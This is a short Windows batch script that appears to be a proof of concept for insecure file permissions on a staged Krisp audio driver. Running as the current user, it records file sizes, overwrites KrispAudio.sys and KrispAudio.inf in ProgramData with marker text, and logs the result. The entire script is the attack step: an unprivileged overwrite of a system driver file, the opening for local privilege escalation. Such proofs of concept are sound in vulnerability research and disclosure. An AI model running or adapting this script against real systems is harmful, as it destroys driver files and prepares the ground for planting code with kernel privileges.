@echo off
set OUT=C:\temp\own.out
set SYS=C:\ProgramData\Krisp\Drivers\audio\x64\KrispAudio.sys
set INF=C:\ProgramData\Krisp\Drivers\audio\x64\KrispAudio.inf
echo --- %USERNAME% writing the staged driver --- > %OUT%
for %%A in (%SYS%) do echo BEFORE_SYS_SIZE=%%~zA >> %OUT%
for %%A in (%INF%) do echo BEFORE_INF_SIZE=%%~zA >> %OUT%
echo COMPROMISED_BY_STANDARD_USER > %SYS% 2>>%OUT%
for %%A in (%SYS%) do echo AFTER_SYS_SIZE=%%~zA >> %OUT%
echo COMPROMISED_INF > %INF% 2>>%OUT%
for %%A in (%INF%) do echo AFTER_INF_SIZE=%%~zA >> %OUT%
type %SYS% >> %OUT% 2>&1